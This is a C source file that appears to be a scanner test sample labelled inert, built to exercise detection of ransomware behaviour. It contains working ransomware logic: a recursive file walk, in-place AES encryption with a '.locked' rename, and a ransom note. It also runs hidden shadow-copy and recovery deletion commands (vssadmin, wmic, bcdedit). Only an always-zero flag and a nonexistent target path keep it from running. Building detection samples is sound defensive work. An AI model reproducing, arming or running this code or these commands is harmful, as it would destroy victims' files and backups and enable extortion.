/* MalSight static test corpus - ransomware-style capability.
 *
 * INERT. `armed` is volatile and always 0, and the only directory it would
 * walk is a MalSight test path that does not exist. Expected findings:
 * recursive file enumeration, file encryption with WinCrypt AES (T1486),
 * shadow-copy and recovery deletion command lines (T1490), a ransom note.
 */
#include <windows.h>
#include <wincrypt.h>
#include <stdio.h>
#include <string.h>

static volatile int armed = 0;

static const char NOTE[] =
    "YOUR FILES HAVE BEEN ENCRYPTED. Contact recover@malsight-test.example "
    "with your ID to get the decryption key.";
static const char *INHIBIT[] = {
    "vssadmin.exe delete shadows /all /quiet",
    "wmic shadowcopy delete",
    "bcdedit /set {default} recoveryenabled no",
};

static void encrypt_file(HCRYPTKEY key, const char *path)
{
    HANDLE file = CreateFileA(path, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (file == INVALID_HANDLE_VALUE)
        return;
    BYTE buffer[4096 + 16];
    DWORD got = 0, put = 0;
    if (ReadFile(file, buffer, 4096, &got, NULL) && got) {
        DWORD length = got;
        CryptEncrypt(key, 0, TRUE, 0, buffer, &length, sizeof buffer);
        SetFilePointer(file, 0, NULL, FILE_BEGIN);
        WriteFile(file, buffer, length, &put, NULL);
    }
    CloseHandle(file);
    char renamed[MAX_PATH];
    snprintf(renamed, sizeof renamed, "%s.locked", path);
    MoveFileA(path, renamed);
}

static void walk(HCRYPTKEY key, const char *dir)
{
    char pattern[MAX_PATH], child[MAX_PATH];
    WIN32_FIND_DATAA found;
    snprintf(pattern, sizeof pattern, "%s\\*", dir);
    HANDLE search = FindFirstFileA(pattern, &found);
    if (search == INVALID_HANDLE_VALUE)
        return;
    do {
        if (!strcmp(found.cFileName, ".") || !strcmp(found.cFileName, ".."))
            continue;
        snprintf(child, sizeof child, "%s\\%s", dir, found.cFileName);
        if (found.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
            walk(key, child);
        else
            encrypt_file(key, child);
    } while (FindNextFileA(search, &found));
    FindClose(search);
}

int main(void)
{
    if (armed == 0x4D53) {
        HCRYPTPROV provider;
        HCRYPTKEY key;
        if (CryptAcquireContextA(&provider, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT) &&
            CryptGenKey(provider, CALG_AES_256, CRYPT_EXPORTABLE, &key)) {
            walk(key, "C:\\MalSightTestDoesNotExist");
            CryptDestroyKey(key);
            CryptReleaseContext(provider, 0);
        }
        for (size_t i = 0; i < sizeof INHIBIT / sizeof *INHIBIT; i++)
            WinExec(INHIBIT[i], SW_HIDE);
        FILE *note = fopen("README_DECRYPT.txt", "w");
        if (note) {
            fputs(NOTE, note);
            fclose(note);
        }
    }
    puts("MalSight static test file (ransomware-style capability). Inert.");
    return 0;
}
